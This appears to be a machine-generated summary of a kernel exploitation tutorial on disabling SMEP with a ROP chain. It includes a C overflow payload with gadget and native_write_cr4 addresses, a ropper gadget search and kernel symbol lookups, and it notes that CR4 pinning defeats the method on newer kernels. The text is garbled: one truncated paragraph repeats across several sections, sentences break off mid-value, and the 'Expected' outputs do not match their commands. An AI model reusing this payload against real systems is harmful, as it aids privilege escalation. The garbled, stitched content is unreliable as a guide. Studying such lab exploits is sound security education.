# Kernel ROP - Disabling SMEP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C4A9931368D20ABE`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/kernel/smep/kernel-rop-disabling-smep.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/kernel/smep/kernel-rop-disabling-smep.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Using the same setuo as ret2usr, we make one single modification in run.sh: Now if we load the VM and run our exploit from last time, we get a kernel panic. Kernel Panic It's worth noting what it looks like for the future - especially these 3 lines:

## Concept

Using the same setuo as ret2usr, we make one single modification in run.sh: Now if we load the VM and run our exploit from last time, we get a kernel panic. Kernel Panic It's worth noting what it looks like for the future - especially these 3 lines:

## Objective

Reproduce the documented solution for Kernel ROP - Disabling SMEP and recover the flag.

## Prerequisites

- Using the same setuo as ret2usr, we make one single modification in run.sh: Now if we load the VM and run our exploit from last time, we get a kernel panic. Kernel Panic It's worth noting what it looks like for the future - especially these 3 lines:

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Overwriting CR4
- Overwriting CR4 (command 2)
- Putting it all together
- Failure

## Tools

file, git

## Phases

### analysis: Overwriting CR4

So, instead of just returning back to userspace, we will try to overwrite CR4. Luckily, the kernel contains a very useful function for this: native_write_cr4(val). This function quite literally overwrites CR4. Assuming KASLR is still off, we can get the address of this function via /proc/kallsyms (if we update init to log us in as root): Ok, it's located at 0xffffffff8102b6d0. What do we want to change CR4 to? If we look at the kernel panic above, we see this line: CR4 is currently 0x00000000001

```bash
./extract-vmlinux bzImage > vmlinux
file vmlinux
vmlinux: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), statically linked, BuildID[sha1]=3003c277e62b32aae3cfa84bb0d5775bd2941b14, stripped
```

**Expected:** ~ # cat /proc/kallsyms | grep native_write_cr4
ffffffff8102b6d0 T native_write_cr4
...
[    1.654685] CR2: 00000000004016b9 CR3: 0000000001292000 CR4: 00000000001006b0

### analysis: Overwriting CR4 (command 2)

So, instead of just returning back to userspace, we will try to overwrite CR4. Luckily, the kernel contains a very useful function for this: native_write_cr4(val). This function quite literally overwrites CR4. Assuming KASLR is still off, we can get the address of this function via /proc/kallsyms (if we update init to log us in as root): Ok, it's located at 0xffffffff8102b6d0. What do we want to change CR4 to? If we look at the kernel panic above, we see this line: CR4 is currently 0x00000000001

```bash
ropper -f vmlinux --search "pop rdi"
0xffffffff811e08ec: pop rdi; ret;
```

**Expected:** ~ # cat /proc/kallsyms | grep native_write_cr4
ffffffff8102b6d0 T native_write_cr4
...
[    1.654685] CR2: 00000000004016b9 CR3: 0000000001292000 CR4: 00000000001006b0

### analysis: Putting it all together

All that changes in the exploit is the overflow: We can then compile it and run.

```c
// overflow
uint64_t payload[20];

int i = 6;

payload[i++] = 0xffffffff811e08ec;      // pop rdi; ret
payload[i++] = 0x6b0;
payload[i++] = 0xffffffff8102b6d0;      // native_write_cr4
payload[i++] = (uint64_t) escalate;

write(fd, payload, 0);
```

### analysis: Failure

This fails. Why? If we look at the resulting kernel panic, we meet an old friend: SMEP is enabled again. How? If we debug the exploit, we definitely hit both the gadget and the call to native_write_cr4(). What gives? Well, if we look at the source, there's another feature: Essentially, it will check if the val that we input disables any of the bits defined in cr4_pinned_bits. This value is set on boot, and stops "sensitive CR bits" from being modified. If they are, they are unset. Effectively, m

```c
void __no_profile native_write_cr4(unsigned long val)
{
	unsigned long bits_changed = 0;

set_register:
	asm volatile("mov %0,%%cr4": "+r" (val) : : "memory");

	if (static_branch_likely(&cr_pinning)) {
		if (unlikely((val & cr4_pinned_mask) != cr4_pinned_bits)) {
			bits_changed = (val & cr4_pinned_mask) ^ cr4_pinned_bits;
			val = (val & ~cr4_pinned_mask) | cr4_pinned_bits;
			goto set_register;
		}
		/* Warn after we've corrected the changed bits. */
		WARN_ONCE(bits_changed, "pinned CR4 bits changed: 0x%lx!?\n",
			  bits_changed);
	}
}
```

**Expected:** [    1.542923] unable to execute userspace code (SMEP?) (uid: 0)
[    1.545224] BUG: unable to handle page fault for address: 00000000004016b9
[    1.547037] #PF: supervisor instruction fetch in kernel mode

## Failed Approaches / Negative Results

- This fails. Why? If we look at the resulting kernel panic, we meet an old friend: SMEP is enabled again. How? If we debug the exploit, we definitely hit both the gadget and the call to native_write_cr4(). What gives? Well, if we look at the source, there's another feature: Essentially, it will check if the val that we input disables any of the bits defined in cr4_pinned_bits. This value is set on boot, and stops "sensitive CR bits" from being modified. If they are, they are unset. Effectively, modifying CR4 doesn't work any longer - and hasn't since version 5.3-rc1.

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/kernel/smep/kernel-rop-disabling-smep.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/kernel/smep/kernel-rop-disabling-smep.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
